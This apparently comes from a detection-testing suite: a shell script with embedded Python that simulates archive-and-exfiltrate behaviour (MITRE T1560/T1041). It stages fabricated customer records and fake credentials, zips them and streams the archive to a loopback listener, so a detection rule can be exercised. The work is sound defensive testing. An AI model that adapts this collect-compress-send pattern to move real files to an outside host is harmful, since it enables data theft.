#!/bin/bash
# Data exfiltration simulation — MITRE T1560 (Archive Collected Data) +
# T1041 (Exfiltration Over C2 Channel)
#
# Technique being represented: staging sensitive-looking files, archiving
# them, then transferring the archive to an attacker-controlled endpoint
# — the "collect, compress, then a burst outbound transfer" pattern
# threat-detection-engine's data_exfiltration behavior rule watches for.
#
# Safety: the "sensitive" files are fabricated by this script with
# obviously-fake placeholder content — no real user file (Documents,
# Desktop, credentials, anything pre-existing) is ever read or touched.
# The "exfiltration" destination is a listener this same script starts on
# loopback — no external host or real network destination is ever
# involved. The sandbox directory and its archive are removed on exit.

set -euo pipefail
cd "$(dirname "${BASH_SOURCE[0]}")/.."
source lib/common.sh

sim_banner "Data Exfiltration" "T1560 - Archive Collected Data / T1041 - Exfiltration Over C2 Channel"

TARGET_DIR="$SIM_DATA_DIR/exfil_sim"
rm -rf "$TARGET_DIR"
mkdir -p "$TARGET_DIR"
ARCHIVE_PATH="$SIM_DATA_DIR/exfil_staged.zip"

cleanup_exfil_sim() {
  rm -rf "$TARGET_DIR" "$ARCHIVE_PATH"
  sim_log "cleanup: removed staged files and archive"
}
trap cleanup_exfil_sim EXIT

sim_log "staging fabricated 'sensitive-looking' files (fake content, not real user data)"
cat > "$TARGET_DIR/fake_customer_records.csv" <<'EOF'
id,name,note
1,Jane Simulated,this is fabricated placeholder data for testing only
2,John Simulated,this is fabricated placeholder data for testing only
EOF
cat > "$TARGET_DIR/fake_credentials.txt" <<'EOF'
service=simulated-internal-tool
username=simulated_user
password=this-is-not-a-real-credential-fabricated-for-testing
EOF

sim_log "archiving staged files (mimics the real technique's collection-then-compress step)"
(cd "$SIM_DATA_DIR" && zip -q -r "$ARCHIVE_PATH" "exfil_sim")

python3 - "$LOOPBACK" "$ARCHIVE_PATH" "$SIM_LOG_DIR/data_exfiltration_sim.log" <<'PYEOF'
import os
import socket
import sys
import threading

loopback, archive_path, log_path = sys.argv[1], sys.argv[2], sys.argv[3]

listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
listener.bind((loopback, 0))
port = listener.getsockname()[1]
listener.listen(1)
print(f"exfil 'drop point' listening on {loopback}:{port} (simulated attacker infrastructure -- this machine only)")

received_bytes = {"n": 0}

def accept_and_count():
    conn, _ = listener.accept()
    with conn:
        while True:
            chunk = conn.recv(4096)
            if not chunk:
                break
            received_bytes["n"] += len(chunk)

server_thread = threading.Thread(target=accept_and_count, daemon=True)
server_thread.start()

archive_size = os.path.getsize(archive_path)
client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
client.connect((loopback, port))
with open(archive_path, "rb") as f:
    client.sendfile(f)
client.close()

server_thread.join(timeout=3)
listener.close()

line = f"exfiltrated {received_bytes['n']}/{archive_size} bytes of staged archive to loopback:{port}"
print(line)
with open(log_path, "a") as log:
    log.write(line + "\n")
PYEOF

sim_log "data exfiltration simulation complete — data never left this machine"
sim_done
# cleanup_exfil_sim runs automatically here via the EXIT trap
